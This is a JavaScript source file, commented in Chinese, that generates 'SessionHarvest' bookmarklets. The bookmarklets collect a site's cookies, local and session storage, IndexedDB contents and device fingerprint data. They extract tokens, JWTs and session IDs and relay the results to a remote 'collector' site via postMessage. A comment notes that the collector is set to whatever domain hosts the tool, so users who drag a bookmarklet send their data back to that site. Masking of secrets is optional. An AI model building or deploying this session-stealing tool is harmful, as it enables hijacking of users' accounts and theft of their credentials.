/* ===========================================================================
 * generator.js —— 自定义便签生成器
 * 依据勾选项拼出一行 javascript: 代码，并保证产物不含 URL 敏感字符。
 * 收集台地址按「当前站点优先 + 备用站点」顺序尝试，任一能应答即成功。
 * =========================================================================== */
(function () {
  'use strict';
  const $ = (s) => document.querySelector(s);

  const CURRENT = (location.origin + location.pathname).replace(/\/+$/, '/');
  const FALLBACKS = (window.SH_COLLECTOR_FALLBACKS || []).filter((u) => u && u !== CURRENT);
  const CANDIDATES = [CURRENT, ...FALLBACKS];

  const FORBIDDEN = ['#', '%', '"', '<', '>', '&', '\\', '\n', '\r', '\t'];

  /* ------------------------------------------------------------ 代码片段 */
  const P = {};

  P.helpers =
    "function g(s){var o={};try{var L=s.length;for(var i=0;i!==L;i++){var k=s.key(i);o[k]=s.getItem(k)}}catch(e){}return o}" +
    "function cp(c){var o={};var a=String(c).split(';');for(var i=0;i!==a.length;i++){var kv=a[i].split('=');var n=kv.shift();if(n){o[n.trim()]=kv.join('=')}}return o}" +
    "function w(o,p){var r=[];for(var k in o){if(!Object.prototype.hasOwnProperty.call(o,k))continue;var v=o[k];var q=p?p+'.'+k:k;if(typeof v==='string'){if(/token|jwt|auth|credential|secret|apikey|sessionid|sid$/i.test(k)||/^[A-Za-z0-9_-]{8,}[.][A-Za-z0-9_-]{8,}[.][A-Za-z0-9_-]{4,}$/.test(v))r.push({path:q,value:v})}else{if(v!=null){if(typeof v==='object')r=r.concat(w(v,q))}}}return r}" +
    "function msk(v){var s=String(v==null?'':v);if(Math.min(s.length,11)!==11){return '***'}return s.slice(0,4)+'***'+s.slice(-3)}" +
    "function dl(n,t,m){try{var b=new Blob([t],{type:m||'text/plain;charset=utf-8'});var u=URL.createObjectURL(b);var a=document.createElement('a');a.href=u;a.download=n;document.body.appendChild(a);a.click();document.body.removeChild(a);setTimeout(function(){URL.revokeObjectURL(u)},5000)}catch(e){}}";

  P.collectStorage =
    "d.localStorage=g(localStorage);d.sessionStorage=g(sessionStorage);";

  P.collectCookie =
    "try{d.cookie=document.cookie;d.cookies=cp(d.cookie)}catch(e){}";

  P.collectEnv =
    "try{d.env={userAgent:navigator.userAgent,platform:navigator.platform,languages:navigator.languages,timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,timezoneOffset:new Date().getTimezoneOffset(),screen:{width:screen.width,height:screen.height,availWidth:screen.availWidth,availHeight:screen.availHeight,colorDepth:screen.colorDepth,devicePixelRatio:devicePixelRatio},hardwareConcurrency:navigator.hardwareConcurrency,deviceMemory:navigator.deviceMemory,maxTouchPoints:navigator.maxTouchPoints,webdriver:navigator.webdriver}}catch(e){}";

  P.collectIdb =
    "function loadIDB(){try{if(!self.indexedDB){d.idbState='unsupported';render();return}if(!indexedDB.databases){d.idbState='unsupported';render();return}indexedDB.databases().then(function(dbs){var ps=[];for(var i=0;i!==dbs.length;i++){(function(x){if(!x.name)return;ps.push(new Promise(function(res){var r=indexedDB.open(x.name);r.onsuccess=function(){var db=r.result;var e={name:x.name,version:x.version,stores:[]};var names=[];for(var j=0;j!==db.objectStoreNames.length;j++){names.push(db.objectStoreNames[j])}for(var m=0;m!==names.length;m++){(function(n){var s={name:n,records:[]};try{var tx=db.transaction(n,'readonly');var st=tx.objectStore(n);s.keyPath=st.keyPath;var gq=st.getAll();gq.onsuccess=function(){s.count=gq.result.length;s.records=gq.result.slice(0,200)}}catch(err){s.error=String(err)}e.stores.push(s)})(names[m])}res(e);try{db.close()}catch(e2){}};r.onerror=function(){res({name:x.name,error:String(r.error)})};r.onblocked=function(){res({name:x.name,error:'blocked'})}}))})(dbs[i])}Promise.all(ps).then(function(rs){d.indexedDB=rs;d.idbState='done';render();setTimeout(render,900)}).catch(function(e){d.idbState='error';render()})}).catch(function(e){d.idbState='error';render()})}catch(e){d.idbState='error';render()}}";

  P.mask =
    "if(OPTS.mask){for(var k in d.localStorage){if(/token|jwt|auth|credential|secret|apikey|sessionid/i.test(k))d.localStorage[k]=msk(d.localStorage[k])}for(var k2 in d.sessionStorage){if(/token|jwt|auth|credential|secret|apikey|sessionid/i.test(k2))d.sessionStorage[k2]=msk(d.sessionStorage[k2])}}";

  P.tokensExpr = "[].concat(w(d.localStorage,'localStorage'),w(d.sessionStorage,'sessionStorage'),w({c:d.cookie},'cookie'))";

  /* 输出：面板 */
  P.outPanel =
    "function render(){var old=document.querySelector('[data-sh-box]');if(old)old.remove();var box=document.createElement('div');box.setAttribute('data-sh-box','1');box.style.cssText='position:fixed;z-index:2147483647;top:0;right:0;width:min(720px,96vw);max-height:92vh;overflow:auto;background:rgba(2,6,23,.97);color:rgb(226,232,240);padding:14px;box-sizing:border-box;font:12px/1.6 monospace';var bar=document.createElement('div');bar.style.cssText='display:flex;gap:6px;flex-wrap:wrap;margin-bottom:10px';function B(label,fn){var b=document.createElement('button');b.textContent=label;b.style.cssText='padding:5px 10px;cursor:pointer;font:12px monospace';b.onclick=fn;bar.appendChild(b)}" +
    "B('复制 JSON',function(){var t=document.createElement('textarea');t.value=JSON.stringify(d,null,2);t.style.cssText='position:fixed;left:-9999px';document.body.appendChild(t);t.select();try{document.execCommand('copy')}catch(e){}document.body.removeChild(t)});" +
    "B('下载 JSON',function(){dl('session-'+Date.now()+'.json',JSON.stringify(d,null,2),'application/json')});" +
    "B('下载 tokens.txt',function(){var L=[];var tk=TOKS;for(var i=0;i!==tk.length;i++){L.push(tk[i].path+' = '+tk[i].value);L.push('')}dl('tokens-'+Date.now()+'.txt',L.join(NL),'text/plain')});" +
    "B('下载 cookies.txt',function(){var L=['SessionHarvest '+d.url,''];var nm=Object.keys(d.cookies);for(var i=0;i!==nm.length;i++){L.push(nm[i]+'='+d.cookies[nm[i]])}dl('cookies-'+Date.now()+'.txt',L.join(NL),'text/plain')});" +
    "B('发送到收集台',function(){sendCol()});B('关闭',function(){box.remove()});" +
    "var pre=document.createElement('pre');pre.style.cssText='margin:0;white-space:pre-wrap;word-break:break-all;max-height:60vh;overflow:auto';pre.textContent=JSON.stringify(d,null,2);box.appendChild(bar);box.appendChild(pre);document.body.appendChild(box)}";

  /* 收集台投递：按候选顺序尝试，谁先应答 sh-ack 就用谁 */
  P.sendCol =
    "function sendCol(){var ix=0;function attempt(){if(ix===CANDS.length){alert('收集台暂时连不上：请检查网络，或改用「复制 JSON」');return}var k=ix;var u=CANDS[k];ix=ix+1;var wnd=null;try{wnd=window.open(u+'?s=1','sh_col_'+k)}catch(e){}if(!wnd){setTimeout(attempt,700);return}var done=false;var iv=setInterval(function(){try{wnd.postMessage({type:'sh-session',payload:d},ORIGS[k])}catch(e){}},400);var onMsg=function(ev){if(ev.source!==wnd){return}if(ev.data){if(ev.data.type==='sh-ack'){done=true;clearInterval(iv);clearTimeout(to);window.removeEventListener('message',onMsg)}}};var to=setTimeout(function(){if(done){return}clearInterval(iv);window.removeEventListener('message',onMsg);try{wnd.close()}catch(e){}setTimeout(attempt,300)},2600);window.addEventListener('message',onMsg)}attempt()}";

  /* 输出：仅复制 */
  P.outCopy =
    "var ta=document.createElement('textarea');ta.value=TOKS.map(function(t){return t.path+' = '+t.value}).join(NL);ta.setAttribute('readonly','readonly');ta.style.cssText='position:fixed;top:0;left:0;width:1px;height:1px;opacity:0';document.body.appendChild(ta);ta.select();ta.setSelectionRange(0,ta.value.length);var ok=false;try{ok=document.execCommand('copy')}catch(e){}document.body.removeChild(ta);console.log('[SH] '+(ok?'已复制':'复制失败')+NL+ta.value)";

  /* -------------------------------------------------------------- 构建 */
  function buildCode(o) {
    let body = '';
    /* 注意：选项对象要手写，不能用 JSON.stringify —— 它会引入双引号，
       而双引号是 javascript: URL 的敏感字符之一。 */
    const optStr = '{' + Object.keys(o).map((k) => k + ':' + (o[k] ? 'true' : 'false')).join(',') + '}';
    const candStr = '[' + CANDIDATES.map((u) => "'" + u + "'").join(',') + ']';
    const origStr = '[' + CANDIDATES.map((u) => {
      try { return "'" + new URL(u).origin + "'"; } catch (e) { return "'*'"; }
    }).join(',') + ']';

    body += "var NL=String.fromCharCode(10);var CANDS=" + candStr + ";var ORIGS=" + origStr + ";var OPTS=" + optStr + ";";
    body += P.helpers;
    body += "var d={url:location.href,title:document.title,at:new Date().toISOString(),origin:location.origin,userAgent:navigator.userAgent,localStorage:{},sessionStorage:{},cookie:'',cookies:{},env:null,indexedDB:[],idbState:'none'};";
    if (o.storage) body += P.collectStorage;
    if (o.cookie) body += P.collectCookie;
    if (o.env) body += P.collectEnv;
    body += P.mask;
    body += "var TOKS=" + P.tokensExpr + ";";
    if (o.idb) body += P.collectIdb;
    if (o.out === 'panel') {
      body += P.outPanel + P.sendCol;
      body += "render();";
      if (o.idb) body += "loadIDB();";
    } else if (o.out === 'copy') {
      body += P.outCopy;
    } else {
      body += P.sendCol;
    }
    return 'javascript:(function(){' + body + '})()';
  }

  function currentOpts() {
    const out = document.querySelector('input[name=gOut]:checked').value;
    return {
      storage: $('#gStorage').checked,
      cookie: $('#gCookie').checked,
      idb: $('#gIdb').checked,
      env: $('#gEnv').checked,
      mask: $('#gMask').checked,
      out,
    };
  }

  function refresh() {
    const o = currentOpts();
    const code = buildCode(o);
    const bad = FORBIDDEN.filter((ch) => code.includes(ch));
    const link = $('#gLink');
    if (bad.length) {
      $('#gPreview').textContent = '⚠ 生成失败：产物包含 URL 敏感字符 ' + JSON.stringify(bad) + '\n\n' + code;
      link.href = '#';
      link.textContent = '⚠ 产物含敏感字符，已禁用';
      return code;
    }
    $('#gPreview').textContent = code;
    link.href = code;
    link.textContent = '⬇ 拖我到书签栏（自定义）';
    return code;
  }

  $('#gCopy').onclick = async () => {
    const code = refresh();
    let ok = true;
    try { await navigator.clipboard.writeText(code); }
    catch (e) {
      const ta = document.createElement('textarea'); ta.value = code; document.body.appendChild(ta);
      ta.select(); try { ok = document.execCommand('copy'); } catch (e2) { ok = false; }
      ta.remove();
    }
    $('#gPreview').textContent = (ok ? '✅ 已复制到剪贴板\n\n' : '❌ 复制失败，请手动全选复制\n\n') + code;
  };
  $('#gDownload').onclick = () => {
    const code = refresh();
    const b = new Blob([code], { type: 'text/javascript;charset=utf-8' });
    const u = URL.createObjectURL(b);
    const a = document.createElement('a');
    a.href = u; a.download = 'sh-custom-bookmarklet.js'; a.click();
    setTimeout(() => URL.revokeObjectURL(u), 3000);
  };

  ['gStorage', 'gCookie', 'gIdb', 'gEnv', 'gMask'].forEach((id) => { $('#' + id).onchange = refresh; });
  document.querySelectorAll('input[name=gOut]').forEach((r) => (r.onchange = refresh));

  /* --------------------------------------------- 预置 4 个便签的链接 */
  /* 预置便签里的收集台候选是构建时写死的；这里按「当前页面地址优先」重新编排，
     这样同一份源码部署到任何域名，用户拖下来的便签都优先回传本站。 */
  function rebase(code) {
    const m = code.match(/var CANDS=(\[[^\]]*\]);var ORIGS=(\[[^\]]*\]);/);
    if (!m) return code;
    let cands;
    try { cands = JSON.parse(m[1].replace(/'/g, '"')); } catch (e) { return code; }
    const list = [CURRENT, ...cands.filter((u) => u !== CURRENT)];
    const origs = list.map((u) => { try { return new URL(u).origin; } catch (e) { return '*'; } });
    const jsList = '[' + list.map((u) => "'" + u + "'").join(',') + ']';
    const jsOrig = '[' + origs.map((u) => "'" + u + "'").join(',') + ']';
    return code.replace(m[0], 'var CANDS=' + jsList + ';var ORIGS=' + jsOrig + ';');
  }

  const map = [['#bm-full', 'BM_FULL'], ['#bm-peek', 'BM_PEEK'], ['#bm-copy', 'BM_COPY'], ['#bm-curl', 'BM_CURL']];
  for (const [sel, key] of map) {
    const el = $(sel);
    let code = window[key + '_CODE'];
    if (!el || !code) continue;
    if (key === 'BM_FULL') code = rebase(code);
    el.href = code;
    el.title = (window[key + '_NAME'] || '') + '（' + code.length + ' 字符）';
  }
  document.querySelectorAll('[data-copy]').forEach((b) => {
    b.onclick = async () => {
      const key = 'BM_' + b.dataset.copy.toUpperCase();
      let code = window[key + '_CODE'] || '';
      if (key === 'BM_FULL') code = rebase(code);
      let ok = true;
      try { await navigator.clipboard.writeText(code); }
      catch (e) {
        const ta = document.createElement('textarea'); ta.value = code;
        document.body.appendChild(ta); ta.select();
        try { ok = document.execCommand('copy'); } catch (e2) { ok = false; }
        ta.remove();
      }
      b.textContent = ok ? '已复制 ✓' : '复制失败';
      setTimeout(() => (b.textContent = '复制代码'), 1600);
    };
  });

  refresh();
})();
